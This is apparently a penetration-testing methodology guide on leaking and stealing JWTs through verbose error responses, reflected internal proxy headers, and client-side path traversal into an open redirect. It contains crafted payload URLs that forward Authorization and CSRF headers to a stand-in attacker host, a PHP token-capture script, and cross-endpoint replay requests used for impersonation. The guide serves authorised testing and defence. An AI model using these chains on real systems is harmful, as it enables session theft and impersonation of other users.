# JWT Token Disclosure and Theft

## Overview

JWTs can be exfiltrated without breaking cryptography when applications inadvertently expose them through error responses, internal service header leakage, or client-side request construction flaws. These token disclosure bugs are often higher severity than cryptographic attacks because they yield fully valid, server-signed tokens that bypass all verification.

Three patterns are documented here: (1) verbose server error responses that embed newly minted JWT in response body; (2) internal proxy JWT reflected in response headers via path traversal, then replayed cross-endpoint; and (3) client-side path traversal combined with same-origin open redirect that causes browser to send Authorization headers to attacker-controlled server.

## Indicators of Vulnerability

- Error responses (4xx/5xx) with unusually large body size — `500` returning several kilobytes when typical responses are small is suspicious
- Response bodies or headers containing strings matching JWT format: three base64url segments separated by dots (`eyJ...eyJ...sig`)
- Internal proxy headers (e.g., `Gitlab-Workhorse-Upload`, `X-Internal-Auth`) appearing in HTTP responses to external callers
- Client-side JavaScript that constructs API request URLs by concatenating URL parameters into path segments without validation
- Endpoints that accept or process requests without authentication when they should require it (detectable with Caido Autorize plugin)
- application uses mixed authentication schemes — some endpoints use session cookies while others use JWTs, creating gaps in auth enforcement

## Variant 1: JWT Leaked in Verbose Error Response

### Exploitation Methodology

Some applications generate JWT as part of internal request processing before performing authorization checks. If authorization check then fails (or endpoint is missing one entirely) and error handler exposes internal state, newly minted JWT may appear in error response body — before it was even intended for caller.

Detection approach: use [Caido Autorize plugin](https://github.com/Quitten/Autorize) to automatically replay every proxied request with different user's credentials and with no credentials at all. It flags responses that are unexpectedly large or that return sensitive content. `500` response that is significantly larger than norm (e.g., ~8 KB vs typical small responses) warrants inspection for JWT strings.

Steps:
1. Replay requests unauthenticated (remove cookies/tokens) to find endpoints that behave differently.
2. Sort Caido HTTP History responses by size; inspect large 4xx/5xx responses.
3. Search response bodies for JWT-shaped strings (`eyJ`), `Authorization`, `Bearer`, `token`, or UUIDs.
4. Decode any JWT found and test it against other authenticated endpoints to determine its scope.

### Example Requests and Responses

**Unauthenticated request that triggers error and discloses JWT:**

```http
POST /api/{project_id}/duplicate HTTP/1.1
Host: target.example.com
Content-Type: application/json

{}
```

**Response — HTTP 500 with JWT embedded in stack trace (~8 KB):**

```http
HTTP/1.1 500 Internal Server Error
Content-Type: application/json
Content-Length: 8192

{
  "error": "Internal server error",
  "stack": "...",
  "context": {
    "token": "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VySWQiOiI5ZTQ2ZmFjMy1lMGM2LTQ1MzItYWY2Yy0zZmU3ODQ0NGNlZjIiLCJwcm9qZWN0SWQiOiI1ZTgyMmE3Yi05NTYzLTRhZTQtOTgyMC1jMzliYWQ4YjcxNWQiLCJhY2Nlc3NUeXBlIjoiZWRpdCIsImlhdCI6MTU4MTk2MTU0fQ.SIGNATURE"
  }
}
```

**Decoded leaked token:**

```json
{
  "userId": "9e46fac3-e0c6-4532-af6c-3fe78444cef2",
  "projectId": "5e822a7b-9563-4ae4-9820-c39bad8b715d",
  "accessType": "edit",
  "iat": 158196154
}
```

`accessType: "edit"` claim grants read and write access to specified project.

**Decode any JWT found in response body:**

```bash
# Quick decode of the payload segment without verification
echo "eyJ1c2VySWQiOiI5ZTQ2ZmFjMy1lMGM2LTQ1MzItYWY2Yy0zZmU3ODQ0NGNlZjIiLCJwcm9qZWN0SWQiOiI1ZTgyMmE3Yi05NTYzLTRhZTQtOTgyMC1jMzliYWQ4YjcxNWQiLCJhY2Nlc3NUeXBlIjoiZWRpdCIsImlhdCI6MTU4MTk2MTU0fQ" | \
  python3 -c "import sys,base64,json; parts=sys.stdin.read().strip().split('.'); print(json.dumps(json.loads(base64.b64decode(parts[0]+'==').decode()),indent=2))"
```

**Replay leaked JWT against other JWT-authenticated endpoints:**

```http
GET /api/{project_id}/download HTTP/1.1
Host: target.example.com
Authorization: Bearer <LEAKED_JWT>
```

## Variant 2: Internal JWT Leaked via Path Traversal and Replayed Cross-Endpoint

### Exploitation Methodology

In systems using internal proxy (such as Workhorse-style proxy that sits between external clients and backend Rails/API server), proxy may generate internal service-to-service JWTs and attach them to forwarded requests as headers. If proxy reflects these internal headers back to external callers in error or edge-case response, JWT is exposed. Second flaw — insufficient scope or audience validation on another endpoint — then allows leaked internal JWT to be replayed with different parameters.

Steps:
1. Identify internal proxy header names that may contain JWTs (e.g., `Gitlab-Workhorse-Upload`, `X-Internal-Auth`, `X-Forwarded-Token`).
2. Inject path traversal sequences into URL parameters of endpoints handled by proxy.
3. Inspect response (headers and body) for internal JWT values being reflected back.
4. Identify second endpoint that accepts same internal JWT header but with different parameters (e.g., identity or impersonation field).
5. Replay leaked JWT to second endpoint, substituting values to impersonate other identities.

### Example Requests and Responses

**Stage 1: Leak internal proxy JWT via path traversal:**

```http
POST /api/v4/projects/<project_id>/terraform/state/%2e%2e%2f%2e%2e%2f%2e%2e%2fany HTTP/1.1
Host: target.example.com
Private-Token: <your-own-valid-token>
Content-Type: application/json

{}
```

Path traversal (`%2e%2e%2f` = `../`) causes proxy to generate and attach internal JWT. JWT appears in response headers:

```http
HTTP/1.1 422 Unprocessable Entity
Gitlab-Workhorse-Upload: eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.<payload>.<signature>
```

**Stage 2: Replay leaked JWT cross-endpoint, enumerating identities:**

```http
POST /-/push_from_secondary/2/<namespace>/<repo>.git/git-receive-pack HTTP/1.1
Host: target.example.com
Gitlab-Workhorse-Upload: <LEAKED_JWT>
Geo-GL-Id: key-1
Content-Type: application/x-git-receive-pack-request

<git pack data>
```

By iterating `key-1`, `key-2`, `key-3` etc. In `Geo-GL-Id` header, any registered SSH key holder can be impersonated — enabling arbitrary Git pushes to any repository without knowing any user's credentials.

**Detection checklist:**

1. Confirm target application uses internal proxy layer (e.g., GitLab Workhorse, Nginx with upstream pass, similar architecture).
2. Confirm that secondary cross-endpoint with identity impersonation parameters exists.
3. Send path-traversal requests to proxy-handled endpoints and inspect all response headers for JWT-shaped strings.
4. Identify whether leaked JWT is accepted without audience/scope restrictions on other endpoints.

## Variant 3: Client-Side Path Traversal + Same-Origin Redirect Header Theft

### Exploitation Methodology

In single-page applications (SPAs), JavaScript often constructs API request URLs by concatenating values from URL parameters directly into request path. If application also has open redirect endpoint on same origin (or API subdomain), attacker can inject path traversal sequences into URL parameter that cause API request to resolve to redirect endpoint, which then forwards request — along with all sensitive headers such as `Authorization: Bearer <JWT>` or `x-csrf-token` — to attacker-controlled server.

`%26` (`&`) suffix neutralization technique is useful when application appends fixed suffix to constructed path: appending `%26` converts suffix into harmless query parameter than path segment.

Key requirements:
1. Open redirect exists on same origin or API subdomain.
2. Client-side JS reads URL parameter and uses it in API request path (without normalization or validation).
3. JS request includes sensitive headers (JWT, CSRF tokens).
4. Browser follows same-origin redirects and forwards headers.

### Example Requests and Responses

**Chain A: CSRF Token Theft**

Application loads `https://target.example.com/?code=VALUE` and JavaScript makes credentialed request to `/verify/VALUE` including `x-csrf-token` header.

Craft URL with path traversal into open redirect:

```
https://target.example.com/?code=../redirect%3furl%3dhttps://attacker.example.com/capture.php
```

JS constructs `/verify/../redirect?url=https://attacker.example.com/capture.php`, which normalizes to `/redirect?url=https://attacker.example.com/capture.php`. Browser follows redirect and sends `x-csrf-token` header to attacker.

**Attacker capture server (PHP):**

```php
<?php
// Capture incoming CSRF token from the redirected request headers
header('Access-Control-Allow-Origin: *');
header('Access-Control-Allow-Headers: x-requested-with,x-csrf-token');

foreach (getallheaders() as $key => $value) {
    if ($key == 'x-csrf-token') {
        file_put_contents('csrf_token.txt', $value);  // write stolen token to file
    }
}
?>
```

**Chain B: JWT Theft with %26 suffix neutralization**

Application loads `https://target.example.com/app/VALUE` and JavaScript makes request to `/check/VALUE/please` on `api.target.example.com` including `Authorization: Bearer <JWT>`.

Open redirect requires pre-registered reference. Register one pointing to attacker server, then craft:

```
https://target.example.com/app/..%2fredirect%3freference%3dx-x-x-x%26
```

Breakdown of payload:
- `..%2f` = `../` — path traversal to exit `/check/` path
- `redirect%3f` = `redirect?` — hit open redirect endpoint
- `reference%3dx-x-x-x` = `reference=x-x-x-x` — pre-registered redirect target
- `%26` = `&` — **neutralizes `/please` suffix** by converting it into second query parameter (`&/please` is ignored or treated as key with no value)

JS requests `/check/../redirect?reference=x-x-x-x&/please`, which redirects to attacker server with JWT in `Authorization` header.

**Reconnaissance steps:**

```bash
# Step 1: Identify client-side JavaScript that builds API URLs from URL parameters
# Look for patterns like:
#   fetch('/verify/' + params.get('code'))
#   axios.get('/check/' + pathValue + '/please')

# Step 2: Check if the constructed path is normalized or validated before the request
# Unvalidated path construction is the prerequisite

# Step 3: Look for open redirect endpoints on the same origin or API subdomain
# Common patterns: /redirect?url=, /out?href=, /go?to=

# Step 4: Test whether path traversal sequences are preserved
# Try: ?code=../test and observe what URL the JS actually requests

# Step 5: Verify which sensitive headers are attached
# Check Caido request for Authorization, x-csrf-token, Cookie headers
```

## Validation and Impact Demonstration

- For Variant 1: confirm leaked JWT is accepted by at least one authenticated endpoint; demonstrate that it grants access to resources belonging to arbitrary project IDs.
- For Variant 2: demonstrate impersonation of multiple identities (e.g., `key-1`, `key-2`) by performing git push to repository attacker should not have access to.
- For Variant 3: set up logging endpoint and demonstrate that victim clicking crafted link causes their JWT or CSRF token to appear in attacker's logs; show downstream action (e.g., profile modification using stolen CSRF token).

## Key Takeaways

- Mixed authentication schemes (some endpoints use cookies, others use JWTs) create gaps where individual endpoints are mistakenly left unauthenticated — Caido Autorize plugin is highly effective at discovering these gaps.
- Error handling must never include token material — internal tokens should be logged server-side only, never returned to external callers.
- Internal service-to-service JWTs (proxy headers) must never be reflected to external clients; recipient endpoints must enforce strict audience and scope validation to prevent cross-endpoint replay.
- Client-side request construction from URL parameters without path normalization is common SPA flaw; path traversal into same-origin open redirect allows header theft without any server-side vulnerability.
- `%26` suffix neutralization technique applies wherever fixed suffix is appended to user-controlled path segment — converting suffix into harmless query parameter.
- UUIDs as identifiers provide defense in depth against IDOR but are not sufficient as sole access control mechanism; leaked token grants access regardless of UUID unguessability.
